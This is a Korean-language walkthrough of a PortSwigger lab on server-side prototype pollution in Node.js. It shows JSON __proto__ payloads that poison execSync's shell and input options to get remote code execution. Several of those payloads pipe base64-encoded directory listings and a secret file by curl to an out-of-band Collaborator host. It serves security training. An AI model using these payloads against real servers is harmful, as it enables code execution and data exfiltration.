# 서버 측 프로토타입 오염으로 민감한 데이터 유출하기

- 원문: [Lab](https://portswigger.net/web-security/prototype-pollution/server-side/lab-exfiltrating-sensitive-data-via-server-side-prototype-pollution)
- 난이도: 🔴 고급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

서버 측 오염으로 민감 데이터 유출.

## 풀이

주소 변경 요청(JSON)에 `__proto__`를 주입해 서버 측 프로토타입을 오염시키고, 유지보수 작업이 호출하는 `child_process`를 통해 RCE·데이터 유출을 수행한다.

1. `POST /my-account/change-address`가 JSON을 받고 사용자 객체를 반환함을 확인, Repeater로 보낸다.
2. 폴루션 소스 확인 — `json spaces`로 응답 들여쓰기가 바뀌면 성공:

```
"__proto__": { "json spaces": 10 }
```

3. 관리자 패널의 "유지보수 작업"이 백그라운드 `child_process`를 띄우는 것을 확인한다. `execSync` 옵션을 오염시켜 Collaborator로 콜백:

```
"__proto__": {
  "shell": "vim",
  "input": ":! curl https://YOUR-COLLABORATOR-ID.oastify.com\n"
}
```

작업 실행 후 Collaborator 상호작용이 오면 RCE 확인.
4. 홈 디렉터리를 유출:

```
"input": ":! ls /home/carlos | base64 | curl -d @- https://YOUR-COLLABORATOR-ID.oastify.com\n"
```

디코딩하면 `node_apps`, `secret` 확인.
5. secret 파일 유출:

```
"input": ":! cat /home/carlos/secret | base64 | curl -d @- https://YOUR-COLLABORATOR-ID.oastify.com\n"
```

디코딩한 값을 제출한다.

## 포인트

- 서버 측 프로토타입 폴루션으로 `child_process.execSync`의 `shell`/`input` 옵션을 오염 → RCE.
- `json spaces` 응답 들여쓰기 변화가 폴루션 성공의 탐지 신호.
